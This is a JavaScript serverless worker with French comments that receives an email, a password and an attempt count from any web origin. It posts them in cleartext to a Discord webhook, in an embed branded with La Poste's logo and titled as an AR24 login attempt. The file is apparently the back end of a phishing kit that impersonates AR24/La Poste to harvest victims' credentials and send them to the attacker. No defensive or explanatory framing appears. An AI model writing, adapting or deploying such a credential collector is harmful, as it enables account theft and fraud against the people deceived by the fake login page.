const DISCORD_WEBHOOK_URL = "https://discordapp.com/api/webhooks/YOUR_WEBHOOK_ID/YOUR_WEBHOOK_TOKEN";

export default {
  async fetch(request) {
    // Gérer CORS
    const origin = request.headers.get("Origin");
    const corsHeaders = {
      "Access-Control-Allow-Origin": origin || "*",
      "Access-Control-Allow-Methods": "POST, OPTIONS",
      "Access-Control-Allow-Headers": "Content-Type",
    };

    // Répondre aux requêtes OPTIONS EN PREMIER
    if (request.method === "OPTIONS") {
      return new Response(null, {
        status: 204,
        headers: corsHeaders,
      });
    }

    // Autoriser les requêtes POST uniquement
    if (request.method !== "POST") {
      return new Response("Method not allowed", { status: 405 });
    }

    try {
      // Récupérer et parser le JSON
      const data = await request.json();
      const { email, password, tentative } = data;

      // Valider les données
      if (!email || !password) {
        return new Response(
          JSON.stringify({ error: "Email et password requis" }),
          { status: 400, headers: { "Content-Type": "application/json", ...corsHeaders } }
        );
      }

      // Construire le message Discord
      const discordMessage = {
        content: `🔐 **Tentative de connexion AR24**`,
        embeds: [
          {
            title: "Connexion détectée",
            color: 16711680, // Rouge
            fields: [
              {
                name: "📧 Email",
                value: `\`${email}\``,
                inline: false,
              },
              {
                name: "🔑 Mot de passe",
                value: `\`${password}\``,
                inline: false,
              },
              {
                name: "📊 Tentative",
                value: `${tentative}/3`,
                inline: true,
              },
              {
                name: "⏰ Heure",
                value: `<t:${Math.floor(Date.now() / 1000)}:F>`,
                inline: true,
              },
            ],
            footer: {
              text: "AR24 - Login Tracker",
              icon_url: "https://upload.wikimedia.org/wikipedia/fr/9/92/La_Poste_logo.png",
            },
            thumbnail: {
              url: "https://upload.wikimedia.org/wikipedia/fr/9/92/La_Poste_logo.png",
            },
          },
        ],
      };

      // Envoyer vers Discord
      const discordResponse = await fetch(DISCORD_WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(discordMessage),
      });

      if (!discordResponse.ok) {
        console.error(
          `Discord error: ${discordResponse.status} ${discordResponse.statusText}`
        );
        return new Response(
          JSON.stringify({
            status: "error",
            message: "Erreur lors de l'envoi vers Discord",
          }),
          {
            status: 500,
            headers: { "Content-Type": "application/json", ...corsHeaders },
          }
        );
      }

      // Répondre au client
      return new Response(
        JSON.stringify({
          status: "success",
          message: "Données reçues et envoyées vers Discord",
        }),
        {
          status: 200,
          headers: { "Content-Type": "application/json", ...corsHeaders },
        }
      );
    } catch (error) {
      console.error("Worker error:", error);
      return new Response(
        JSON.stringify({
          status: "error",
          message: error.message,
        }),
        {
          status: 500,
          headers: { "Content-Type": "application/json", ...corsHeaders },
        }
      );
    }
  },
};
